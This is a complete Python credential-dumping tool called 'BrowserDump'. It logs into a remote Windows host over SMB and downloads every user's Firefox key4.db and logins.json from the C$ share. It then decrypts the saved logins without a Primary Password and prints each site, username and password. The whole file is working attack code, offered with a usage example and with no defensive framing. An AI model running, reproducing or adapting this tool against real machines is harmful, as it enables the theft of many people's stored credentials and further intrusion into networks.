#!/usr/bin/env python3
"""
BrowserDump -- firefox_quick.py

Download and decrypt Firefox passwords WITHOUT Primary Password.

Usage:
  python3 firefox_quick.py <host> -u <smb_user> -p <smb_pass>

Example:
  python3 firefox_quick.py 192.168.1.50 -u admin -p 'Password123'

The script:
  1. Connects via SMB and downloads key4.db, cert9.db, logins.json from all
     Firefox profiles of all users.
  2. Decrypts saved passwords (without Primary Password).
  3. Outputs: URL | Login | Password.
"""
import argparse
import json
import ntpath
import sqlite3
import sys
import tempfile
from base64 import b64decode
from hashlib import sha1, sha384, pbkdf2_hmac
from pathlib import Path
import hmac as hm

try:
    from impacket.smbconnection import SMBConnection
except ImportError:
    print("impacket required: pip install impacket", file=sys.stderr)
    sys.exit(1)

try:
    from pyasn1.codec.der import decoder
except ImportError:
    print("pyasn1 required: pip install pyasn1", file=sys.stderr)
    sys.exit(1)

try:
    from Cryptodome.Cipher import DES3, AES
    from Cryptodome.Util.Padding import unpad
except ImportError:
    print("pycryptodome required: pip install pycryptodome", file=sys.stderr)
    sys.exit(1)

SHARE = "C$"
FIREFOX_PROFILES = "Users\\{}\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles"
SKIP_USERS = {".", "..", "All Users", "Default", "Default User", "Public"}
CKA_ID = bytes.fromhex("f8000000000000000000000000000001")


# --- SMB utilities ----------------------------------------------------------------

def smb_connect(host, user, password, domain=""):
    """Establish an SMB connection and authenticate."""
    conn = SMBConnection(host, host, None)
    conn.login(user, password, domain)
    return conn


def smb_list(conn, path):
    """List directory entries via SMB, excluding '.' and '..'."""
    p = ntpath.normpath(path)
    if not p.endswith("*"):
        p = ntpath.join(p, "*")
    try:
        return [e for e in conn.listPath(SHARE, p) if e.get_longname() not in (".", "..")]
    except Exception:
        return []


def smb_download(conn, remote_path):
    """Download a file into memory via SMB. Returns bytes or None on failure."""
    data = []
    try:
        conn.getFile(SHARE, remote_path, lambda d: data.append(d))
        return b"".join(data)
    except Exception:
        return None


# --- Firefox profile discovery ----------------------------------------------------

def discover_firefox_profiles(conn):
    """Return list of (user, profile_id, smb_base_path) for all Firefox profiles on the host."""
    profiles = []
    for user_entry in smb_list(conn, "Users"):
        if not user_entry.is_directory():
            continue
        user = user_entry.get_longname()
        if user in SKIP_USERS or user.startswith("."):
            continue
        base = FIREFOX_PROFILES.format(user)
        for pd in smb_list(conn, base):
            if pd.is_directory():
                profiles.append((user, pd.get_longname(), ntpath.join(base, pd.get_longname())))
    return profiles


# --- Decryption -------------------------------------------------------------------

def _hash_password(global_salt: bytes, password: bytes) -> bytes:
    """NSS intermediate key: SHA-384 if global_salt is 48 bytes, otherwise SHA-1."""
    if len(global_salt) == 48:
        return sha384(global_salt + password).digest()
    return sha1(global_salt + password).digest()


def _decrypt_moz_3des(global_salt, password, entry_salt, cipher_data):
    """Decrypt using NSS 3DES (pbeWithSha1AndTripleDES-CBC)."""
    hp = sha1(global_salt + password).digest()
    pes = entry_salt + b"\x00" * (20 - len(entry_salt))
    chp = sha1(hp + entry_salt).digest()
    k1 = hm.new(chp, pes + entry_salt, sha1).digest()
    tk = hm.new(chp, pes, sha1).digest()
    k2 = hm.new(chp, tk + entry_salt, sha1).digest()
    k = k1 + k2
    iv = k[-8:]
    key = k[:24]
    return DES3.new(key, DES3.MODE_CBC, iv).decrypt(cipher_data)


def _decrypt_pbe(asn1_tuple, password: bytes, global_salt: bytes):
    """
    Decrypt a PBE block from key4.db.
    asn1_tuple -- result of decoder.decode(blob).
    """
    algo = str(asn1_tuple[0][0][0])

    if algo == "1.2.840.113549.1.12.5.1.3":      # pbeWithSha1AndTripleDES-CBC
        entry_salt = asn1_tuple[0][0][1][0].asOctets()
        cipher_t   = asn1_tuple[0][1].asOctets()
        return _decrypt_moz_3des(global_salt, password, entry_salt, cipher_t), algo

    if algo == "1.2.840.113549.1.5.13":           # pkcs5 PBES2 / AES-256-CBC
        entry_salt  = asn1_tuple[0][0][1][0][1][0].asOctets()
        iter_count  = int(asn1_tuple[0][0][1][0][1][1])
        key_length  = int(asn1_tuple[0][0][1][0][1][2])
        iv          = b"\x04\x0e" + asn1_tuple[0][0][1][1][1].asOctets()
        cipher_t    = asn1_tuple[0][1].asOctets()
        k   = _hash_password(global_salt, password)
        key = pbkdf2_hmac("sha256", k, entry_salt, iter_count, dklen=key_length)
        return AES.new(key, AES.MODE_CBC, iv).decrypt(cipher_t), algo

    raise ValueError(f"Unknown PBE algorithm: {algo}")


def extract_nss_key(key4_bytes: bytes, master_password: bytes = b""):
    """
    Extract the login decryption key from key4.db (bytes).
    Returns (key_bytes, algo_str) or (None, None).
    """
    with tempfile.NamedTemporaryFile(suffix=".db", delete=False) as tmp:
        tmp_path = tmp.name
        tmp.write(key4_bytes)

    conn = sqlite3.connect(tmp_path)
    cur = conn.cursor()
    cur.execute("SELECT item1, item2 FROM metadata WHERE id='password'")
    row = cur.fetchone()
    if not row:
        conn.close()
        return None, None

    global_salt = row[0]
    item2       = row[1]

    try:
        tup = decoder.decode(item2)
        clear, algo = _decrypt_pbe(tup, master_password, global_salt)
    except Exception as e:
        conn.close()
        return None, None

    if clear != b"password-check\x02\x02":
        conn.close()
        return None, None

    # Extract key from nssPrivate
    cur.execute("SELECT a11, a102 FROM nssPrivate")
    key_bytes = None
    for a11, a102 in cur.fetchall():
        if a11 is None or a102 != CKA_ID:
            continue
        try:
            tup2 = decoder.decode(a11)
            raw, _ = _decrypt_pbe(tup2, master_password, global_salt)
        except Exception:
            continue
        # Strip PKCS7 padding
        if raw and raw[-1] <= 16:
            try:
                raw = unpad(raw, AES.block_size)
            except Exception:
                pass
        if len(raw) in (24, 32):
            key_bytes = raw
            break

    conn.close()
    Path(tmp_path).unlink(missing_ok=True)
    return key_bytes, algo


def decrypt_nss_field(data_b64: str, key: bytes, algo: str) -> str:
    """Decrypt an encryptedUsername or encryptedPassword field."""
    raw = b64decode(data_b64)
    asn = decoder.decode(raw)[0]
    iv          = asn[1][1].asOctets()
    ciphertext  = asn[2].asOctets()

    if len(iv) == 8 or len(key) == 24:          # 3DES
        return DES3.new(key[:24], DES3.MODE_CBC, iv).decrypt(ciphertext).rstrip(b"\x08\x07\x06\x05\x04\x03\x02\x01").decode("utf-8", errors="replace")
    else:                                         # AES-256
        clear = AES.new(key[:32], AES.MODE_CBC, iv).decrypt(ciphertext)
        try:
            clear = unpad(clear, AES.block_size)
        except Exception:
            pass
        return clear.decode("utf-8", errors="replace")


def process_firefox_logins(logins_bytes: bytes, key: bytes, algo: str):
    """Decrypt all logins from logins.json bytes. Returns list of (url, login, password)."""
    data = json.loads(logins_bytes.decode("utf-8"))
    results = []
    for entry in data.get("logins", []):
        try:
            login = decrypt_nss_field(entry["encryptedUsername"], key, algo)
            pwd   = decrypt_nss_field(entry["encryptedPassword"],  key, algo)
            results.append((entry.get("hostname", ""), login, pwd))
        except Exception:
            continue
    return results


# --- Main logic -------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        description="BrowserDump -- Firefox password decryption WITHOUT Primary Password",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("host",       help="IP or hostname (SMB)")
    parser.add_argument("-u", "--username", required=True)
    parser.add_argument("-p", "--password", required=True)
    parser.add_argument("-d", "--domain",   default="")
    args = parser.parse_args()

    print(f"\n[*] Connecting to {args.host} (SMB)...", flush=True)
    try:
        conn = smb_connect(args.host, args.username, args.password, args.domain)
    except Exception as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(1)
    print(f"[+] Connected: {args.username}@{args.host}")

    profiles = discover_firefox_profiles(conn)
    if not profiles:
        print("[!] No Firefox profiles found.", file=sys.stderr)
        sys.exit(1)

    print(f"[*] Firefox profiles found: {len(profiles)}")

    found_any = False
    for user, profile_id, base_path in profiles:
        print(f"\n[*] Processing: {user}\\{profile_id}")

        key4_raw = smb_download(conn, ntpath.join(base_path, "key4.db"))
        logins_raw = smb_download(conn, ntpath.join(base_path, "logins.json"))

        if not key4_raw:
            print(f"  [!] Failed to download key4.db (browser may be open)")
            continue
        if not logins_raw:
            print(f"  [!] logins.json not found -- no saved passwords")
            continue

        print(f"  [+] key4.db: {len(key4_raw)} bytes, logins.json: {len(logins_raw)} bytes")

        key, algo = extract_nss_key(key4_raw, master_password=b"")
        if key is None:
            print(f"  [!] Failed to extract key. Primary Password may be set.")
            continue

        logins = process_firefox_logins(logins_raw, key, algo)
        if not logins:
            print(f"  [!] No saved logins found.")
            continue

        print(f"  [+] Decrypted logins: {len(logins)}\n")
        print(f"  {'URL':<40} {'Login':<25} {'Password'}")
        print(f"  {'-'*95}")
        for url, login, pwd in logins:
            print(f"  {url:<40} {login:<25} {pwd}")
            found_any = True

    conn.logoff()
    if not found_any:
        print("\n[!] No passwords found.")
    else:
        print("\n[+] Done.")


if __name__ == "__main__":
    main()
